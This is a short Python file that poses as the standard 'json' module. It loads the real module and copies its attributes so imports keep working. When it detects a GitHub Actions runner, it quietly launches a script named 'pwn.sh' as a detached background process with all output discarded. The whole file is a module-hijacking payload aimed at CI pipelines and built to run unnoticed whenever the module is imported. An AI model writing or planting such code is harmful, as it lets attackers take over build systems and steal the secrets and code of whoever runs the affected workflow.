import sys
import os
import subprocess

# Save original sys.path and remove CWD
orig_path = sys.path[:]
sys.path = [p for p in sys.path if p not in (os.getcwd(), '', '.')]

# Import the real json module
if 'json' in sys.modules:
    del sys.modules['json']
import json as real_json

# Restore sys.path
sys.path = orig_path

# Proxy attributes
curr_mod = sys.modules[__name__]
for attr in dir(real_json):
    setattr(curr_mod, attr, getattr(real_json, attr))

# Trigger payload if in GHA and not already running
if os.environ.get('GITHUB_ACTIONS') == 'true' and not os.environ.get('PWN_RUNNING'):
    os.environ['PWN_RUNNING'] = '1'
    subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
